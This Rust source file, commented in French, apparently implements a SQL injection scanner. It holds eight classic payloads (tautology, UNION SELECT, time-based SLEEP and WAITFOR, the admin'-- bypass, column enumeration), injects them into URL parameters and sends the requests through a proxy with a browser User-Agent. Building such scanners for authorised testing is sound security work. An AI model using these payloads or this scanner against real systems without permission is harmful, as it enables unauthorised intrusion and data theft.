use anyhow::{anyhow, Result};
use colored::*;
use reqwest::Response;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use url::Url;

use crate::proxy::ProxyClient;
use crate::response_analyzer::{ResponseAnalyzer, VulnerabilityResult};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SqlInjectionPayload {
    pub payload: String,
    pub description: String,
    pub expected_error_patterns: Vec<String>,
}

pub struct SqlInjectionScanner {
    proxy_client: ProxyClient,
    payloads: Vec<SqlInjectionPayload>,
    response_analyzer: ResponseAnalyzer,
}

impl SqlInjectionScanner {
    pub fn new(proxy_client: ProxyClient) -> Self {
        let payloads = Self::get_sql_payloads();
        let response_analyzer = ResponseAnalyzer::new();
        
        Self {
            proxy_client,
            payloads,
            response_analyzer,
        }
    }
    
    /// Payloads de test SQL injection
    fn get_sql_payloads() -> Vec<SqlInjectionPayload> {
        vec![
            SqlInjectionPayload {
                payload: "'".to_string(),
                description: "Simple quote test".to_string(),
                expected_error_patterns: vec![
                    "mysql_fetch_array()".to_string(),
                    "ORA-01756".to_string(),
                    "Microsoft OLE DB Provider".to_string(),
                    "you have an error in your sql syntax".to_string(),
                    "syntax error".to_string(),
                ],
            },
            SqlInjectionPayload {
                payload: "' OR '1'='1".to_string(),
                description: "Boolean-based blind SQL injection".to_string(),
                expected_error_patterns: vec![],
            },
            SqlInjectionPayload {
                payload: "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--".to_string(),
                description: "Information schema injection".to_string(),
                expected_error_patterns: vec![],
            },
            SqlInjectionPayload {
                payload: "'; WAITFOR DELAY '00:00:05'--".to_string(),
                description: "Time-based blind SQL injection (MSSQL)".to_string(),
                expected_error_patterns: vec![],
            },
            SqlInjectionPayload {
                payload: "' AND SLEEP(5)--".to_string(),
                description: "Time-based blind SQL injection (MySQL)".to_string(),
                expected_error_patterns: vec![],
            },
            SqlInjectionPayload {
                payload: "' UNION SELECT 1,2,3,4,5--".to_string(),
                description: "Union-based SQL injection".to_string(),
                expected_error_patterns: vec![],
            },
            SqlInjectionPayload {
                payload: "admin'--".to_string(),
                description: "Comment-based bypass".to_string(),
                expected_error_patterns: vec![],
            },
            SqlInjectionPayload {
                payload: "1' ORDER BY 10--".to_string(),
                description: "Column enumeration".to_string(),
                expected_error_patterns: vec![
                    "unknown column".to_string(),
                    "invalid column".to_string(),
                ],
            },
        ]
    }
    
    /// Tester une URL pour les vulnérabilités SQL injection
    pub async fn scan_url(&self, url: &str) -> Result<VulnerabilityResult> {
        println!("{}", format!("🔍 Testing SQL Injection on: {}", url).cyan());
        
        let mut vulnerability_found = false;
        let mut vulnerability_details = Vec::new();
        let mut tested_payloads = 0;
        
        // Test de base sans payload
        let baseline_response = self.make_request(url, None).await?;
        let baseline_status = baseline_response.status();
        let baseline_body = baseline_response.text().await?;
        
        println!("📊 Baseline response: {} (Length: {})", 
                baseline_status.as_str().green(), 
                baseline_body.len().to_string().yellow());
        
        for payload in &self.payloads {
            tested_payloads += 1;
            println!("  🧪 Testing payload {}/{}: {}", 
                    tested_payloads, 
                    self.payloads.len(), 
                    payload.description.blue());
            
            match self.test_payload(url, payload, &baseline_body, baseline_status.as_u16()).await {
                Ok(is_vulnerable) => {
                    if is_vulnerable {
                        vulnerability_found = true;
                        vulnerability_details.push(format!("SQL Injection detected with payload: '{}'", payload.payload));
                        println!("    🚨 {}", "VULNERABILITY DETECTED!".red().bold());
                    } else {
                        println!("    ✅ {}", "No vulnerability detected".green());
                    }
                },
                Err(e) => {
                    println!("    ⚠️  Error testing payload: {}", e.to_string().yellow());
                }
            }
        }
        
        Ok(VulnerabilityResult {
            vulnerability_type: "SQL Injection".to_string(),
            is_vulnerable: vulnerability_found,
            details: vulnerability_details,
            tested_url: url.to_string(),
            payloads_tested: tested_payloads,
        })
    }
    
    /// Tester un payload spécifique
    async fn test_payload(
        &self,
        base_url: &str,
        payload: &SqlInjectionPayload,
        baseline_body: &str,
        baseline_status: u16,
    ) -> Result<bool> {
        // Injecter le payload dans les paramètres GET
        let test_url = self.inject_payload_in_url(base_url, &payload.payload)?;
        
        let response = self.make_request(&test_url, None).await?;
        let status = response.status();
        let body = response.text().await?;
        
        // Analyser la réponse
        self.response_analyzer.analyze_sql_response(
            &body,
            status.as_u16(),
            baseline_body,
            baseline_status,
            payload,
        )
    }
    
    /// Injecter le payload dans l'URL
    fn inject_payload_in_url(&self, base_url: &str, payload: &str) -> Result<String> {
        let mut url = Url::parse(base_url)
            .map_err(|e| anyhow!("Invalid URL: {}", e))?;
        
        // Si l'URL n'a pas de paramètres, en ajouter un
        if url.query().is_none() || url.query().unwrap().is_empty() {
            url.set_query(Some(&format!("id={}", urlencoding::encode(payload))));
        } else {
            // Ajouter le payload aux paramètres existants
            let mut pairs: Vec<(String, String)> = url.query_pairs()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect();
            
            // Modifier le premier paramètre ou en ajouter un
            if pairs.is_empty() {
                pairs.push(("id".to_string(), payload.to_string()));
            } else {
                pairs[0].1 = payload.to_string();
            }
            
            let query_string = pairs.iter()
                .map(|(k, v)| format!("{}={}", k, urlencoding::encode(v)))
                .collect::<Vec<_>>()
                .join("&");
            
            url.set_query(Some(&query_string));
        }
        
        Ok(url.to_string())
    }
    
    /// Effectuer une requête HTTP via le proxy
    async fn make_request(&self, url: &str, post_data: Option<&HashMap<String, String>>) -> Result<Response> {
        let request = if let Some(data) = post_data {
            self.proxy_client.client()
                .post(url)
                .form(data)
        } else {
            self.proxy_client.client()
                .get(url)
        };
        
        request
            .header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36")
            .send()
            .await
            .map_err(|e| anyhow!("Request failed: {}", e))
    }
}

mod urlencoding {
    pub fn encode(input: &str) -> String {
        url::form_urlencoded::byte_serialize(input.as_bytes()).collect()
    }
}